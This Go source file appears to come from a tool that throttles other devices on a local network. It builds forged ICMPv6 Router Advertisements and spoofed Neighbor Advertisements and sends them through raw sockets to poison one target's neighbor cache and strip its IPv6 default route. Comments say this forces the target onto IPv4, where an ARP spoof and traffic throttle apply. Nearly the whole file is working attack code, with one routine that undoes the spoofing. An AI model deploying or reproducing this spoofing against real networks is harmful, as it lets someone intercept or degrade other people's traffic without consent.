package controller

import (
	"encoding/binary"
	"fmt"
	"net"
	"os"
	"os/exec"
	"strings"
	"syscall"
	"time"
)

const (
	ethPAll  = 0x0003
	ethPIPv6 = 0x86DD
)

// RunRABlackhole sends forged ICMPv6 Router Advertisements with router
// lifetime 0 to one target MAC. The IPv6 destination is ff02::1, but the
// Ethernet destination is the target's unicast MAC, so only that NIC sees it.
// The target drops its IPv6 default route and falls back to IPv4, where the
// existing ARP spoof + tc throttle applies.
func RunRABlackhole(ifaceName, target, gatewayLL, targetMAC, myMAC string) error {
	srcIP := net.ParseIP(gatewayLL)
	if srcIP == nil || !srcIP.IsLinkLocalUnicast() {
		return fmt.Errorf("gateway %q is not an IPv6 link-local address", gatewayLL)
	}
	dstIP := net.ParseIP("ff02::1")
	dstMAC, err := parseMAC6(targetMAC)
	if err != nil {
		return fmt.Errorf("target MAC: %w", err)
	}
	srcMAC, err := parseMAC6(myMAC)
	if err != nil {
		return fmt.Errorf("local MAC: %w", err)
	}

	frame, err := buildRAFrame(dstMAC, srcMAC, srcIP, dstIP, 0, srcMAC)
	if err != nil {
		return err
	}
	naFrame, err := buildNAFrame(dstMAC, srcMAC, srcIP, dstIP)
	if err != nil {
		return err
	}

	_ = target // kept for the child command line and state matching
	for {
		// Poison the target's neighbor cache for the gateway link-local
		// address, then advertise that router with lifetime 0. The NA makes
		// IPv6 packets go to this host (which does not forward IPv6), so the
		// target falls back to IPv4 even if it ignores the RA lifetime.
		if err := sendIPv6Frames(ifaceName, dstMAC, naFrame, frame); err != nil {
			return err
		}
		time.Sleep(time.Second)
	}
}

// parseMAC6 parses a MAC address and insists on the 6-byte Ethernet form;
// EUI-64 and other lengths are rejected with a real reason, not a nil error.
func parseMAC6(s string) (net.HardwareAddr, error) {
	mac, err := net.ParseMAC(s)
	if err != nil {
		return nil, fmt.Errorf("%q: %w", s, err)
	}
	if len(mac) != 6 {
		return nil, fmt.Errorf("%q: not a 6-byte Ethernet address", s)
	}
	return mac, nil
}

// sendIPv6Frames sends Ethernet frames carrying IPv6 payloads to dstMAC on
// ifaceName through one raw packet socket. A send interrupted by a signal is
// retried instead of being skipped.
func sendIPv6Frames(ifaceName string, dstMAC net.HardwareAddr, frames ...[]byte) error {
	iface, err := net.InterfaceByName(ifaceName)
	if err != nil {
		return fmt.Errorf("interface %s: %w", ifaceName, err)
	}
	fd, err := syscall.Socket(syscall.AF_PACKET, syscall.SOCK_RAW, int(htons(ethPAll)))
	if err != nil {
		return fmt.Errorf("raw socket: %w", err)
	}
	defer syscall.Close(fd)
	if err := syscall.Bind(fd, &syscall.SockaddrLinklayer{
		Protocol: htons(ethPAll),
		Ifindex:  iface.Index,
	}); err != nil {
		return fmt.Errorf("bind %s: %w", ifaceName, err)
	}

	var addr [8]uint8
	copy(addr[:], dstMAC)
	to := &syscall.SockaddrLinklayer{
		Protocol: htons(ethPIPv6),
		Ifindex:  iface.Index,
		Halen:    6,
		Addr:     addr,
	}

	for _, pkt := range frames {
		for {
			err := syscall.Sendto(fd, pkt, 0, to)
			if err == syscall.EINTR {
				continue
			}
			if err != nil {
				return fmt.Errorf("send IPv6 frame to %s: %w", dstMAC, err)
			}
			break
		}
	}
	return nil
}

// spawnRABlackhole starts the helper only when the interface has an IPv6
// default route. If the target has no IPv6, the RA is harmless and ignored.
func (c *Controller) spawnRABlackhole(target string) (*exec.Cmd, int, error) {
	gatewayLL := findGatewayLinkLocal(c.iface)
	if gatewayLL == "" {
		return nil, 0, nil
	}
	targetMAC := normalizeMAC(c.getMAC(target))
	if targetMAC == "" {
		return nil, 0, nil
	}
	myMAC := normalizeMAC(c.getMyMAC())
	if myMAC == "" {
		return nil, 0, nil
	}
	exe, err := os.Executable()
	if err != nil {
		return nil, 0, fmt.Errorf("resolve executable: %w", err)
	}
	cmd := exec.Command(exe, "__ra-blackhole", spoofMarker, c.iface, target, gatewayLL, targetMAC, myMAC)
	if err := cmd.Start(); err != nil {
		return nil, 0, fmt.Errorf("start IPv6 RA blackhole: %w", err)
	}
	return cmd, cmd.Process.Pid, nil
}

// restoreRA undoes RunRABlackhole once its helper is stopped: one Router
// Advertisement with a normal lifetime and the real gateway link-layer
// address, so the target restores its IPv6 default route and neighbor entry
// immediately instead of waiting for the router's next periodic RA.
func (c *Controller) restoreRA(ifaceName, targetMAC string) {
	gatewayLL := findGatewayLinkLocal(ifaceName)
	targetMAC = normalizeMAC(targetMAC)
	if gatewayLL == "" || targetMAC == "" {
		return
	}
	dstMAC, err := net.ParseMAC(targetMAC)
	if err != nil || len(dstMAC) != 6 {
		return
	}
	gwMAC := normalizeMAC(neighborMAC(ifaceName, gatewayLL))
	if gwMAC == "" {
		gwMAC = normalizeMAC(c.getGatewayMAC())
	}
	srcMAC, err := net.ParseMAC(gwMAC)
	var lladdr net.HardwareAddr
	if err == nil && len(srcMAC) == 6 {
		lladdr = srcMAC
	} else {
		// Without the real gateway MAC the RA can still restore the default
		// route, but advertising our own MAC as the router would re-poison the
		// neighbor cache, so leave the option out.
		srcMAC, err = net.ParseMAC(normalizeMAC(c.getMyMAC()))
		if err != nil || len(srcMAC) != 6 {
			return
		}
	}
	frame, err := buildRAFrame(dstMAC, srcMAC, net.ParseIP(gatewayLL), net.ParseIP("ff02::1"), 1800, lladdr)
	if err != nil {
		return
	}
	_ = sendIPv6Frames(ifaceName, dstMAC, frame)
}

// neighborMAC reads the link-layer address the kernel currently has for an
// IPv6 neighbor, or "" when the entry is missing or incomplete.
func neighborMAC(ifaceName, ip string) string {
	ipPath := findExecutable("ip")
	if ipPath == "" {
		return ""
	}
	out, err := exec.Command(ipPath, "-6", "neigh", "show", "to", ip, "dev", ifaceName).Output()
	if err != nil {
		return ""
	}
	return parseNeighborMAC(string(out))
}

func parseNeighborMAC(out string) string {
	fields := strings.Fields(out)
	for i := 0; i+1 < len(fields); i++ {
		if fields[i] == "lladdr" {
			return normalizeMAC(fields[i+1])
		}
	}
	return ""
}

func findGatewayLinkLocal(iface string) string {
	ipPath := findExecutable("ip")
	if ipPath == "" {
		return ""
	}
	out, err := exec.Command(ipPath, "-6", "route", "show", "default", "dev", iface).Output()
	if err != nil {
		return ""
	}
	return parseGatewayLinkLocal(string(out))
}

func parseGatewayLinkLocal(out string) string {
	for _, line := range strings.Split(out, "\n") {
		fields := strings.Fields(line)
		for i := 0; i+1 < len(fields); i++ {
			if fields[i] != "via" {
				continue
			}
			ip := net.ParseIP(fields[i+1])
			if ip != nil && ip.IsLinkLocalUnicast() {
				return ip.String()
			}
		}
	}
	return ""
}

// buildRAFrame builds an ICMPv6 Router Advertisement. routerLifetime 0 makes
// hosts drop the default route; a non-nil lladdr adds a Source Link-Layer
// Address option, which hosts also use to repair the router's neighbor entry.
func buildRAFrame(dstMAC, srcMAC net.HardwareAddr, srcIP, dstIP net.IP, routerLifetime uint16, lladdr net.HardwareAddr) ([]byte, error) {
	// ICMPv6 Router Advertisement: type 134, code 0, hop limit 64.
	icmp := make([]byte, 16)
	icmp[0] = 134
	icmp[4] = 64
	binary.BigEndian.PutUint16(icmp[6:8], routerLifetime)
	if lladdr != nil {
		if len(lladdr) != 6 {
			return nil, fmt.Errorf("link-layer address must be 6 bytes")
		}
		icmp = append(icmp, 1, 1) // source link-layer address, 8-byte units
		icmp = append(icmp, lladdr...)
	}
	return wrapICMPv6(dstMAC, srcMAC, srcIP, dstIP, icmp)
}

func buildNAFrame(dstMAC, srcMAC net.HardwareAddr, srcIP, dstIP net.IP) ([]byte, error) {
	// ICMPv6 Neighbor Advertisement for the gateway's link-local address:
	// Router=1, Solicited=0, Override=1, target link-layer address = our MAC.
	icmp := make([]byte, 32)
	icmp[0] = 136
	binary.BigEndian.PutUint32(icmp[4:8], 0xA0000000)
	copy(icmp[8:24], srcIP.To16())
	icmp[24] = 2 // target link-layer address option
	icmp[25] = 1
	copy(icmp[26:32], srcMAC)
	return wrapICMPv6(dstMAC, srcMAC, srcIP, dstIP, icmp)
}

func wrapICMPv6(dstMAC, srcMAC net.HardwareAddr, srcIP, dstIP net.IP, icmp []byte) ([]byte, error) {
	if len(dstMAC) != 6 || len(srcMAC) != 6 {
		return nil, fmt.Errorf("MAC must be 6 bytes")
	}
	src := srcIP.To16()
	dst := dstIP.To16()
	if src == nil || dst == nil {
		return nil, fmt.Errorf("invalid IPv6 address")
	}
	binary.BigEndian.PutUint16(icmp[2:4], 0)
	binary.BigEndian.PutUint16(icmp[2:4], icmpv6Checksum(src, dst, icmp))

	ip6 := make([]byte, 40)
	ip6[0] = 0x60
	binary.BigEndian.PutUint16(ip6[4:6], uint16(len(icmp)))
	ip6[6] = 58 // ICMPv6
	ip6[7] = 255
	copy(ip6[8:24], src)
	copy(ip6[24:40], dst)

	frame := make([]byte, 14+len(ip6)+len(icmp))
	copy(frame[0:6], dstMAC)
	copy(frame[6:12], srcMAC)
	binary.BigEndian.PutUint16(frame[12:14], ethPIPv6)
	copy(frame[14:], ip6)
	copy(frame[14+len(ip6):], icmp)
	return frame, nil
}

func icmpv6Checksum(src, dst net.IP, payload []byte) uint16 {
	sum := uint32(0)
	add := func(b []byte) {
		for i := 0; i+1 < len(b); i += 2 {
			sum += uint32(binary.BigEndian.Uint16(b[i : i+2]))
		}
		if len(b)%2 == 1 {
			sum += uint32(b[len(b)-1]) << 8
		}
	}
	add(src.To16())
	add(dst.To16())
	l := uint32(len(payload))
	sum += l >> 16
	sum += l & 0xffff
	sum += 58 // next header
	add(payload)
	for sum>>16 != 0 {
		sum = (sum & 0xffff) + (sum >> 16)
	}
	return ^uint16(sum)
}

func htons(v uint16) uint16 {
	return v<<8 | v>>8
}
